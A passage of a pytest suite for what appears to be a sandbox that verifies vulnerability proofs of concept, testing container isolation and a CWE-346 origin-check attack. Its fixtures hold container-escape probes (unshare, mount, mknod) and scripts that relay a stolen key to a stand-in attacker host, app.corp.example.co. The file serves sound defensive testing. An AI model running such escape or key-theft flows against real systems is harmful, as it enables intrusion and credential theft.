        assert out["normal_use"]["result"] == "held" and [r["kind"] for r in out["runs"]] == ["trigger", "trigger", "benign", "absent"]
    if kind == "rights" and verdict == "confirmed":
        assert "2001/2001 | 0/0" in text and "권한 상승 증명됨" in text
    if "rootsh" in sc["dockerfile"]:
        assert any("without the target" in w for w in out["summary"]["warnings"])


@pytest.mark.docker
@pytest.mark.network
@pytest.mark.timeout(900)
def test_what_still_holds_the_attacker(tmp_path, cfg, monkeypatch):
    """As root in the container: no way out of it that root of any environment would not have, and nothing of the host but `result`."""
    case = Case(tmp_path, cfg, "run_as")
    assert "person's own account" in json.dumps(case.set(local(text=ACCOUNT.replace("2001", str(os.getuid())))))
    seen: list[dict[str, Any]] = []
    real = docker.DockerRunner._drive

    def look(self, client, err, t, *a):
        seen.append(json.loads(docker.cli("inspect", t).stdout)[0])
        return real(self, client, err, t, *a)
    monkeypatch.setattr(docker.DockerRunner, "_drive", look)
    assert case.set(local()).get("ok")
    probe = """/snitch/prove $SNITCH_NONCE
{ unshare -m true; mount -t tmpfs x /mnt; mknod /dev/sdx b 8 0; } 2>&1 | wc -l > /out/secret
grep -E 'CapBnd|Seccomp:' /proc/self/status >> /out/secret"""
    out = case.prove(RUN_AS % probe.replace("\n", "\\n"), RUN_IT, "rights", RUN_IT, "local")
    assert out["verdict"] == "confirmed", out["summary"]
    h = seen[-1]["HostConfig"]
    assert not h["Privileged"] and h["NetworkMode"] == "none" and h["PidsLimit"] and h["Memory"] and "ALL" in h["CapDrop"]
    assert not {"CAP_SYS_ADMIN", "CAP_SYS_MODULE", "CAP_NET_ADMIN", "CAP_MKNOD", "CAP_SYS_RAWIO", "CAP_DAC_READ_SEARCH"} & set(h["CapAdd"])
    assert {m["Destination"] for m in seen[-1]["Mounts"] if m["RW"]} == {"/job/result"}
    assert not any("no-new-privileges" in o for o in h["SecurityOpt"]) and any(o.startswith("seccomp=") for o in h["SecurityOpt"])
    plain = Case(tmp_path / "2", cfg, "root_get")
    assert plain.set(system()).get("ok")  # everywhere else nothing was loosened
    assert "no-new-privileges" in seen[-1]["HostConfig"]["SecurityOpt"]
    assert set(h["CapAdd"]) == set(seen[-1]["HostConfig"]["CapAdd"])


def test_bubblewrap_says_what_it_cannot_do(tmp_path, cfg):
    cfg["prove"]["backend"] = "bwrap"
    assert "bubblewrap" in Case(tmp_path, cfg, "leak_read").set(notes())["errors"][0]


def test_environment_is_fixed_once_a_poc_ran(tmp_path, monkeypatch):
    from vh.lab import server

    d = tmp_path / "poc_writer" / "a1"
    (d / "try1").mkdir(parents=True)
    monkeypatch.setattr(server, "open_lab", lambda _: (None, None, {"poc_calls": 30}, d))
    with pytest.raises(server.NoLab, match="fixed since"):
        server.do_scene(SimpleNamespace(), notes())


# -- an attacker who is only visited (vh/sandbox/route.py) ------------------------------------------------------------
USER = """\
import os, socket, time, urllib.request
def get(url, origin=None):
    return urllib.request.urlopen(urllib.request.Request(url, headers={"Origin": origin} if origin else {}), timeout=5).read()
target = "http://kb.corp.example:" + os.environ["SNITCH_PORT"]
assert get(target + "/save?%s=%s" % (os.environ["SNITCH_SECRET"], os.environ["SNITCH_GOAL"])) == b"saved"
print("READY", flush=True)
# what a browser does with a page that asks for one thing: it sends the page's origin along and gives the page the answer
for _ in range(200):
    try:
        path = get("http://app.corp.example.co/").decode()
        break
    except OSError:
        time.sleep(0.1)
get("http://app.corp.example.co/got?" + get(target + path, "http://app.corp.example.co").decode())
"""
SERVE = """\
import http.server, os, urllib.request
got = []
class H(http.server.BaseHTTPRequestHandler):
    def log_message(self, *a): pass
    def do_GET(self):
        if self.path.startswith("/got?"):
            got.append(self.path[5:])
        self.send_response(200); self.end_headers()
        self.wfile.write(b"/key" if self.path == "/" else b"ok")
s = http.server.HTTPServer(("127.0.0.2", 80), H)
s.timeout = 15
while not got:
    s.handle_request()
"""
STEAL = SERVE + """save("secret", got[0].encode())
save("goal", urllib.request.urlopen("http://kb.corp.example:%s/show?%s" % (os.environ["SNITCH_PORT"], got[0])).read())
"""
# apart, the key cannot even be used by the attacker: the proof is that it arrived, which the lock checks
STEAL_APART = SERVE + 'save("secret", got[0].encode())\nsave("goal", open_lock(got[0].encode()))\n'
DIRECT = 'save("secret", ask(b"GET /key HTTP/1.1\\r\\nOrigin: http://app.corp.example.com\\r\\n\\r\\n"))\n'


def routed(name: str, apart: bool) -> dict[str, Any]:
    return {"story": "s", "protected": "p", "conditions": [], "lock": True, "victim": {"code": USER.replace("SNITCH_GOAL\"]", "SNITCH_SECRET\"]")},
            "names": {"attacker": ["app.corp.example.co"], "others": ["kb.corp.example"]}, "attacker_apart": apart,
            "launch": {"argv": [f"/target/{name}"], "env": {}, "port": 4444, "ready": "port", "why": "w"}}


@pytest.mark.parametrize("change, says", [
    ({"attacker_apart": True, "victim": None, "lock": False}, "has to come to them"),
    ({"names": {"attacker": ["a.test"], "others": ["a.test"]}}, "cannot belong"),
    ({"names": None, "tls": True}, "give them"),
    ({"names": {"attacker": ["localhost"]}}, "does not match"),
    ({"victim": {"dockerfile": "FROM ubuntu:24.04\n", "command": ["sh"]}}, "full path"),
    ({"victim": {"code": "pass", "command": ["/x"]}}, "victim"),
], ids=["no_victim", "shared_name", "tls", "localhost", "command", "two_kinds"])
def test_route_refused(change, says):
    sc = {k: v for k, v in {**routed("origin_feed", False), **change}.items() if v is not None}
    errs = scene.errors(sc, {"target_path": "/target/origin_feed"})
    assert any(says in e for e in errs), errs


def test_route_files(tmp_path):
    names = {"attacker": ["evil.example"], "others": ["app.example"]}
    certs = route.certificates(names)
    assert certs["attacker"]["key.pem"] != certs["others"]["key.pem"] and set(certs["victim"]) == {"ca.pem"}
    assert "127.0.0.2 evil.example" in route.hosts(names) and "127.0.0.1 app.example" in route.hosts(names)
    got = route.mounts(tmp_path, {"names": names, "certs": certs}, "attacker")
    assert "target=/etc/hosts" in got[1] and (tmp_path / "tls-attacker" / "cert.pem").read_text() == certs["attacker"]["cert.pem"]


@pytest.mark.docker
@pytest.mark.network
@pytest.mark.timeout(900)
@pytest.mark.parametrize("name, apart, normal, verdict", [
    ("origin_feed", True, SERVE.replace('b"/key" if', 'b"/show?x" if'), "confirmed"),
    ("origin_feed_fixed", True, None, "failed"),
    ("origin_feed", False, "direct", "failed"),
], ids=["through_the_user", "fixed", "not_apart"])
def test_attack_through_the_user(tmp_path, cfg, name, apart, normal, verdict):
    """An attacker who cannot connect gets the key only through the user's client, and the comparison takes the same way.
    One who can connect writes the header itself, and so does the normal-use client: nothing is proved."""
    case = Case(tmp_path, cfg, name, cwe="CWE-346")
    got = case.set(routed(name, apart))
    assert got.get("ok"), got
    if normal == "direct":
        normal = DIRECT.replace('save("secret", ', 'key = (').replace('))\n', ')).split(b"\\r\\n\\r\\n")[1]\n') + 'save("secret", key)\nsave("goal", open_lock(key))\n'
    benign = SERVE.replace('b"/key" if', 'b"/show?x" if')
    out = case.prove(STEAL_APART, benign, normal=normal or benign)
    assert out["verdict"] == verdict, out["summary"]
    if normal == "direct" or not apart:
        assert out["normal_use"]["result"] == "reached", out["normal_use"]
    if verdict == "confirmed":
        assert out["normal_use"]["result"] == "held", out["normal_use"]
        text = "\n".join(explain._proof(verdict, out, {"explanation": "", "launch": None})[0])
        assert "kb.corp.example" in text and "커널이 막음" in text


@pytest.mark.docker
@pytest.mark.network
@pytest.mark.timeout(900)
def test_apart_and_a_victim_of_its_own_image(tmp_path, cfg):
    """The kernel refuses the direct way, and the user may be any program on an image of its own."""
    case = Case(tmp_path, cfg, "origin_feed", cwe="CWE-346")
    sc = routed("origin_feed", True)
    system = "FROM ubuntu:24.04\nRUN apt-get update && apt-get install -y --no-install-recommends python3\nCOPY <<EOF /opt/user.py\n" + \
        sc["victim"]["code"].replace("\\", "\\\\").replace("$", "\\$") + "EOF\n"
    sc = {**sc, "tls": True, "victim": {"dockerfile": system, "command": ["/usr/bin/python3", "-u", "/opt/user.py"]}}
    got = case.set(sc)
    assert got.get("ok"), got
    out = case.prove(DIRECT + 'save("goal", b"")\n', 'pass\n', normal=None)
    assert out["verdict"] == "failed" and "ConnectionRefused" in json.dumps(out, default=str), out["summary"]
